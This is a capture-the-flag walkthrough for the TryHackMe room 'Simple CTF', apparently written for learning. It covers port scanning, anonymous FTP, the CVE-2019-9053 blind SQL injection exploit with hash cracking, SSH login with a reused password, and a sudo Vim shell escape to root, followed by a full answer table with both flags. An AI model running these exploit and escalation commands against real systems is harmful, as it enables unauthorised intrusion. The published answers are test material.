# Simple CTF

![91 Simple CTF](../assets/easyctf.jpg)

- **Room:** https://tryhackme.com/room/easyctf
- **Difficulty:** Easy
- **Duration:** 45 min
- **Type:** CTF — single vulnerable Linux machine (CMS Made Simple), user and root flags
- **Creator:** MrSeth6797 (secondary-source attribution; not verified on the official room card)
- **Official description:** "Beginner level ctf"

## Learning objectives

- Enumerate all TCP ports with Nmap, including services moved to non-standard ports.
- Check for anonymous FTP access and use files found there as enumeration clues.
- Enumerate web directories with Gobuster and fingerprint a CMS and its exact version.
- Match a fingerprinted version to a known CVE and understand the vulnerability class behind it.
- Run a public proof-of-concept exploit for an unauthenticated, time-based blind SQL injection.
- Crack a recovered salted password hash with a small common-password wordlist.
- Recognise password reuse between a web application account and a system account, and log in over SSH on a non-standard port.
- Enumerate other users in `/home` and check `sudo -l` for privilege-escalation paths.
- Abuse a passwordless sudo rule for Vim, via its shell escape, to get a root shell.

## Tools used

OpenVPN (or AttackBox), Nmap, FTP client, Gobuster (dirb also works), browser/curl, searchsploit/Exploit-DB as a reference, Python exploit script for CVE-2019-9053 (Exploit-DB 46635), SecLists `best110.txt` (rockyou also works), SSH, `sudo -l`, Vim, GTFOBins as a reference.

## Diagrams

### The attack chain — enumeration to root

```mermaid
flowchart LR
    A[Nmap -p-<br/>21 / 80 / 2222] --> B[Anonymous FTP<br/>pub/ForMitch.txt]
    A --> C[Gobuster<br/>/simple]
    C --> D[CMS Made Simple 2.2.8]
    D --> E[CVE-2019-9053<br/>blind SQLi]
    E --> F[Exploit extracts<br/>mitch + salt + hash]
    F --> G[Crack hash<br/>secret]
    B -.->|password reused,<br/>weak| G
    G --> H[SSH mitch<br/>port 2222]
    H --> I[user.txt flag]
    H --> J[sudo -l<br/>NOPASSWD vim]
    J --> K[sudo vim shell escape]
    K --> L[root<br/>root.txt flag]
```

*Diagram: two enumeration threads — the FTP note and the outdated CMS — converge on one reused weak password, then a sudo misconfiguration finishes the box. Diagram created for this writeup.*

### How the blind SQL injection recovers the password

```mermaid
flowchart TD
    A[Unauthenticated request<br/>to /simple News module] --> B[Injected condition<br/>in m1_idlist parameter]
    B --> C{Condition true?}
    C -->|Yes| D[Response delayed<br/>time-based signal]
    C -->|No| E[Response immediate]
    D --> F[Infer one character<br/>at a time]
    E --> F
    F --> G[Username, email,<br/>salt and password hash]
    G --> H[Try wordlist candidates<br/>salted MD5 comparison]
    H --> I[mitch / secret]
```

*Diagram: a time-based blind injection leaks data through response timing alone, one inferred character at a time. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. Only scan targets you are authorised to test.

### 1. Simple CTF

Connect with the downloaded OpenVPN configuration (or use the AttackBox), start the machine, and note its IP.

#### Enumerate services

Scan all ports, not just the top 1000 — one service is deliberately moved to a high port:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

Open ports: 21/tcp FTP (vsftpd 3.0.3, anonymous login allowed), 80/tcp HTTP (Apache 2.4.18), and 2222/tcp SSH (OpenSSH 7.2p2). That is **2 services under port 1000**, and the higher port runs **ssh**.

#### Anonymous FTP — the ForMitch.txt clue

```bash
ftp <TARGET_IP>
# Name: anonymous
# Password: (blank / any)
ftp> cd pub
ftp> get ForMitch.txt
ftp> bye
cat ForMitch.txt
```

The note complains that Mitch reused the same password for the system user and that it is weak enough to crack in seconds. Two clues in one file: a username (`mitch`) and password reuse. (Exact wording of the note varies slightly between walkthrough transcriptions; the meaning is consistent.)

#### Web enumeration — CMS Made Simple 2.2.8

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
# /simple (301), /robots.txt, ...
```

Browse to `http://<TARGET_IP>/simple`. It is a default CMS Made Simple install, and the page footer gives the exact version: **2.2.8**. Fingerprinting the version is what makes the next step possible.

#### The CVE — unauthenticated SQL injection

Searching that product and version (or `searchsploit "CMS Made Simple"`) leads to **CVE-2019-9053**: an unauthenticated, time-based blind **SQL injection** (answer: `SQLi`) in the News module of CMS Made Simple before 2.2.10, via the `m1_idlist` parameter. The public proof of concept is Exploit-DB 46635.

#### Recover and crack the password

The exploit extracts the CMS account's username, email, salt, and salted password hash character by character through response timing, then tests wordlist candidates against the salted hash:

```bash
searchsploit -m 46635   # or download the PoC script
python3 exploit.py -u http://<TARGET_IP>/simple \
  --crack -w /usr/share/wordlists/SecLists/Passwords/Common-Credentials/best110.txt
```

Recovered credentials: **`mitch` / `secret`**. The room's hint points at the small `best110.txt` list; rockyou cracks it too. Note the script is old — some copies need Python 2, and flag spelling (`--crack` vs `-crack`) varies by copy, so check `python3 exploit.py -h` on the version you grabbed. An alternative route skips the CMS entirely: Hydra against SSH with the username from the FTP note and a common-password list also finds `secret`, but the CVE questions still need the answers above.

#### Log in over SSH — password reuse

The FTP note pays off: the CMS password is also the system password, and SSH is on port 2222:

```bash
ssh mitch@<TARGET_IP> -p 2222
# password: secret
ls
cat user.txt
```

**Answer — user flag: `G00d j0b, keep up!`**

#### Other users and sudo rights

```bash
ls /home
# mitch  sunbath
sudo -l
# User mitch may run the following commands on Machine:
#     (root) NOPASSWD: /usr/bin/vim
```

The other user in the home directory is **`sunbath`**. More importantly, `mitch` may run **vim** as root with no password — and Vim can spawn a shell, which makes it the privilege-escalation lever (a classic GTFOBins entry).

#### Root via the Vim shell escape

```bash
sudo vim -c ':!/bin/sh'
whoami
# root
cat /root/root.txt
```

Equivalently, run `sudo vim` and type `:!/bin/bash` inside Vim. Because Vim itself runs as root under sudo, the escaped shell is a root shell.

**Answer — root flag: `W3ll d0n3. You made it!`**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | How many services are running under port 1000? | `2` |
| 1 | What is running on the higher port? | `ssh` |
| 1 | What's the CVE you're using against the application? | `CVE-2019-9053` |
| 1 | To what kind of vulnerability is the application vulnerable? | `SQLi` |
| 1 | What's the password? | `secret` |
| 1 | Where can you login with the details obtained? | `ssh` |
| 1 | What's the user flag? | `G00d j0b, keep up!` |
| 1 | Is there any other user in the home directory? What's its name? | `sunbath` |
| 1 | What can you leverage to spawn a privileged shell? | `vim` |
| 1 | What's the root flag? | `W3ll d0n3. You made it!` |

Note: 10 entries (1 task) — every question is scored; there is no separate no-answer connection task. Verification: slug `easyctf`, Easy, 45 min, and the description "Beginner level ctf" verified against Bharat's completed-list card; creator MrSeth6797 is secondary-source attribution only and was not verified on the official card. All 10 answers are published identically by multiple independent walkthroughs, so none is marked Verify in lab. Details to preserve exactly: both flags are plain leetspeak sentences with no `THM{...}` wrapper — user flag `G00d j0b, keep up!` (zeros, comma, exclamation mark) and root flag `W3ll d0n3. You made it!` (full stop after `d0n3`); the service/login answers are lowercase `ssh` and the vulnerability answer is `SQLi` (some walkthroughs render it lowercase `sqli`). Credentials along the way: `mitch` / `secret`, reused for CMS Made Simple 2.2.8 at `/simple` and for SSH on port 2222; anonymous FTP exposes `pub/ForMitch.txt`. Caveats: service version banners (vsftpd 3.0.3, Apache 2.4.18, OpenSSH 7.2p2) and the FTP note's exact wording come from walkthroughs and may differ in transcription; the CVE-2019-9053 PoC (Exploit-DB 46635) exists in several copies with differing Python version and `--crack` flag spelling, and either `best110.txt` or rockyou cracks the salted hash.

## Key takeaways

- **Scan all ports.** SSH on 2222 is invisible to a top-1000 scan; `-p-` found the service the whole second half of the box depends on.
- **Anonymous FTP is an information leak.** One readable note disclosed a username, password reuse, and password weakness before any exploitation.
- **Version fingerprinting turns enumeration into exploitation.** "CMS Made Simple" is a guess; "CMS Made Simple 2.2.8" maps straight to CVE-2019-9053.
- **Blind SQL injection still leaks credentials.** No visible output was needed — response timing alone extracted the username, salt, and hash.
- **Password reuse bridges applications and systems.** A web CMS password became an SSH login; unique passwords would have stopped the chain at the CMS.
- **Weak passwords fall to tiny wordlists.** `secret` was in a 110-entry common-password list — length and uniqueness matter more than cleverness.
- **Passwordless sudo for an editor is root.** Any sudo-allowed program that can spawn a shell (Vim included) is a privilege-escalation path; check `sudo -l` first and audit sudoers rules accordingly.

## Sources

- Official room: https://tryhackme.com/room/easyctf
